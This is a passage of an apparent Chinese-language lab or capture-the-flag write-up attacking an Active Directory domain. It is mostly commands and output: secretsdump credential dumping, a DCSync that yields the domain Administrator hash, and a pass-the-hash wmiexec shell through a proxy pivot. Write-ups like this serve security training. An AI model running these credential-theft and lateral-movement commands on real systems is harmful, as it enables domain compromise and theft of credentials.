[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies
​
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.42:445  ...  OK
[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xef418f88c0327e5815e32083619efdf5
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bd8e2e150f44ea79fff5034cad4539fc:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:b40dda6fd91a2212d118d83e94b61b11:::
[*] Dumping cached domain logon information (domain/username:hash)
XIAORANG.LAB/Administrator:$DCC2$10240#Administrator#f9224930044d24598d509aeb1a015766: (2023-08-02 07:52:21+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
XIAORANG\Fileserver$:plain_password_hex:3000310078005b003b0049004e003500450067003e00300039003f0074006c00630024003500450023002800220076003c004b0057005e0063006b005100580024007300620053002e0038002c0060003e00420021007200230030003700470051007200640054004e0078006000510070003300310074006d006b004c002e002f0059003b003f0059002a005d002900640040005b0071007a0070005d004000730066006f003b0042002300210022007400670045006d0023002a002800330073002c00320063004400720032002f003d0078006a002700550066006e002f003a002a0077006f0078002e0066003300
XIAORANG\Fileserver$:aad3b435b51404eeaad3b435b51404ee:951d8a9265dfb652f42e5c8c497d70dc:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0x15367c548c55ac098c599b20b71d1c86a2c1f610
dpapi_userkey:0x28a7796c724094930fc4a3c5a099d0b89dccd6d1
[*] NL$KM
 0000   8B 14 51 59 D7 67 45 80  9F 4A 54 4C 0D E1 D3 29   ..QY.gE..JTL...)
 0010   3E B6 CC 22 FF B7 C5 74  7F E4 B0 AD E7 FA 90 0D   >.."...t........
 0020   1B 77 20 D5 A6 67 31 E9  9E 38 DD 95 B0 60 32 C4   .w ..g1..8...`2.
 0030   BE 8E 72 4D 0D 90 01 7F  01 30 AC D7 F8 4C 2B 4A   ..rM.....0...L+J
NL$KM:8b145159d76745809f4a544c0de1d3293eb6cc22ffb7c5747fe4b0ade7fa900d1b7720d5a66731e99e38dd95b06032c4be8e724d0d90017f0130acd7f84c2b4a
[*] Cleaning up...
[*] Stopping service RemoteRegistry
```

基于Kerberos票据导出hash

```
XIAORANG\Fileserver$:aad3b435b51404eeaad3b435b51404ee:951d8a9265dfb652f42e5c8c497d70dc
```

利用 Fileserver 机器账户进行 DCSync攻击，得到域控hash

```
┌──(root㉿kali)-[/home/kali/Desktop]
└─# proxychains python3 secretsdump.py xiaorang.lab/'Fileserver$':@172.22.60.8 -hashes ':951d8a9265dfb652f42e5c8c497d70dc' -just-dc-user Administrator
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies
​
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.8:445  ...  OK
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.8:135  ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.8:49668  ...  OK
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c3cfdc08527ec4ab6aa3e630e79d349b:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:4502e83276d2275a8f22a0be848aee62471ba26d29e0a01e2e09ddda4ceea683
Administrator:aes128-cts-hmac-sha1-96:38496df9a109710192750f2fbdbe45b9
Administrator:des-cbc-md5:f72a9889a18cc408
[*] Cleaning up...
​
```

```
c3cfdc08527ec4ab6aa3e630e79d349b
```

```

┌──(root㉿kali)-[/home/kali/Desktop]
└─# proxychains python3 wmiexec.py -hashes :c3cfdc08527ec4ab6aa3e630e79d349b xiaorang.lab/Administrator@172.22.60.15 -codec gbk
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies
​
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.15:445  ...  OK
[*] SMBv3.0 dialect used
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.15:135  ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.60.15:51275  ...  OK
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>type C:\users\administrator\flag\flag02.txt
d88888b db       .d8b.  d8888b. db    db .88b  d88.
88'     88      d8' `8b 88  `8D 88    88 88'YbdP`88
88ooo   88      88ooo88 88oobY' 88    88 88  88  88
88~~~   88      88~~~88 88`8b   88    88 88  88  88
88      88booo. 88   88 88 `88. 88b  d88 88  88  88
YP      Y88888P YP   YP 88   YD ~Y8888P' YP  YP  YP
​
flag02: flag{4f75f8d5-2efc-4e41-8b5a-e7281855a9bb}
```

![](./images/09.webp)

横向拿到flag04，这里又忘了截图了，可能比较晚做的，意识不清了，感觉打的有点乱乱的了

`wmiexec.py`

原理： 该脚本主要是WMI来实现命令执行，在躲避AV查杀方面做的最好 依赖 445

```
proxychains python3 wmiexec.py -hashes :c3cfdc08527ec4ab6aa3e630e79d349b Administrator@172.22.60.8 -codec gbk
```

感觉也可以用**`psexec.py`**，但是我这里没有去试，最后也是艰难拿下了

总结下来域内的话，看到扫到的机器，理解起来就是利用那台FILESERVER的服务，去打基于资源的约束委派攻击，获取票据，然后得到票据后再打域内机器，实现域控和横向
